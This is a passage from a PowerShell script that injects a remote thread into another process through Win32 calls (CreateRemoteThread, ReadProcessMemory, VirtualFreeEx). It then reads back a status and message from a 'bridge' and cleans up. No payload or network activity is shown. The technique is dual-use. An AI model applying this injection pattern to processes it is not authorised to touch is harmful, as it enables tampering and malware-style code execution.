$hThread = [IntPtr](N 'CreateRemoteThread' @($hProc, [IntPtr]::Zero, [uint64]0, $entry, $rArgs, [uint32]0, [IntPtr]::Zero))
if ($hThread.ToInt64() -eq 0) { throw ("CreateRemoteThread failed: " + (LastError)) }

$wait = [uint32](N 'WaitForSingleObject' @($hThread, [uint32]($TimeoutSec * 1000)))
$status = -1
$message = ''
if ($wait -eq 0) {
    $res = [Runtime.InteropServices.Marshal]::AllocHGlobal(576)
    [void](N 'ReadProcessMemory' @($hProc, $rArgs, $res, [uint64]576, [IntPtr]::Zero))
    $resBuf = New-Object byte[] 576
    [Runtime.InteropServices.Marshal]::Copy($res, $resBuf, 0, 576)
    [Runtime.InteropServices.Marshal]::FreeHGlobal($res)
    $status = [BitConverter]::ToInt32($resBuf, 56)
    $message = [Text.Encoding]::UTF8.GetString($resBuf, 60, 512)
    $nul = $message.IndexOf([char]0)
    if ($nul -ge 0) { $message = $message.Substring(0, $nul) }
} else {
    $message = "bridge timeout (wait=$wait)"
}

# cleanup target memory
foreach ($r in $script:remote) {
    [void](N 'VirtualFreeEx' @($hProc, $r, [uint64]0, [uint32]0x8000))
}
[void](N 'CloseHandle' @($hThread))
[void](N 'CloseHandle' @($hProc))

if ($status -eq 0) {
    Write-Host "OK $message"
    $global:LASTEXITCODE = 0
    return
} else {
    Write-Host "FAIL stage=$status $message"
    $global:LASTEXITCODE = 1
    return
}
